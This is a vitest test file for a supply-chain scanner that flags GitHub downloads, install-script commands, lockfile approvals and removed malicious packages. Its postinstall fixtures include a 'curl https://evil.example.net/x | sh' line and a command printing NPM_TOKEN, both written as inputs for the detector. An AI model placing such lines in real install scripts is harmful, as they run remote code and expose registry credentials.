// Behaviour held here: github and install commands.
import { describe, expect, it } from 'vitest';
import { analyse, checkLockfile, createRegistry, readLockfile, removedButListed, sampleLockfile, type Approval } from '../src';
import { PJ, snap } from './helpers';

const rulesOn = (files: Record<string, string>) => analyse(snap(files), null).findings.map((f) => `${f.rule} ${f.file}`);
const code = (line: string) => rulesOn({ 'package.json': PJ(), 'index.js': `${line}\n` });

describe('GitHub is not a free pass', () => {
  it('flags the raw file and the programming addresses', () => {
    expect(code('const u = "https://raw.githubusercontent.com/x/y/main/p.sh";')).toContain('N1 index.js');
    expect(code('fetch("https://api.github.com/repos/x/y/contents", opts);')).toContain('N1 index.js');
    expect(code('https.get("https://github.com/x/y/releases/download/v1/tool", done);')).toContain('N1 index.js');
  });
  it('leaves a link to a project page in a comment alone', () => {
    expect(code('// see https://github.com/lodash/lodash#readme')).not.toContain('N1 index.js');
  });
});

describe('a command written straight into an install script is read too', () => {
  const at = (cmd: string) => rulesOn({ 'package.json': PJ({ scripts: { postinstall: cmd } }) });
  it('sees a download that is run', () => {
    expect(at('curl https://evil.example.net/x | sh')).toEqual(expect.arrayContaining(['I1 package.json', 'N1 package.json', 'X1 package.json']));
  });
  it('sees code in the command that reads a secret', () => {
    expect(at('node -e "console.log(process.env.NPM_TOKEN)"')).toEqual(expect.arrayContaining(['E2 package.json', 'X1 package.json']));
  });
  it('says nothing more about a plain build command', () => {
    expect(at('node scripts/build.js').filter((x) => !x.startsWith('I'))).toEqual([]);
  });
});

describe('the built in lockfile holds both examples', () => {
  const approved: Approval = { name: 'garden-seed-index', version: '1.0.1', fingerprint: 'sha512-seed', state: 'approved', reasons: {}, approver: 'A', at: '2026-12-01' };
  it('shows the seed package as approved after a judge approves it', () => {
    const before = checkLockfile(readLockfile(sampleLockfile([])), []);
    expect(before.scriptsUncovered.map((e) => e.name)).toContain('garden-seed-index');
    const after = checkLockfile(readLockfile(sampleLockfile([approved])), [approved]);
    expect(after.approved).toBe(1);
    expect(after.changedFingerprint).toEqual([]);
  });
});

describe('a malicious version that the registry has since removed', () => {
  const gone = (vulns: { id: string; summary?: string }[]) => (async (u: string) => (u.includes('api.osv.dev') ? new Response(JSON.stringify({ vulns })) : new Response('{}', { status: 404 }))) as unknown as typeof fetch;
  it('is still named as listed, and blocked', async () => {
    const c = await removedButListed(createRegistry({ fetch: gone([{ id: 'MAL-2025-20690', summary: 'Malicious code' }]) }), 'flatmap-stream', '0.1.1');
    expect(c?.verdict.level).toBe('blocked');
    expect(c?.line).toBe('flatmap-stream 0.1.1: on the public list of malicious packages. The registry no longer holds this version, so no file was read.');
  });
  it('is left as "not known" when the list holds nothing malicious', async () => {
    expect(await removedButListed(createRegistry({ fetch: gone([{ id: 'GHSA-xxxx' }]) }), 'no-such-package', '1.0.0')).toBeNull();
  });
});
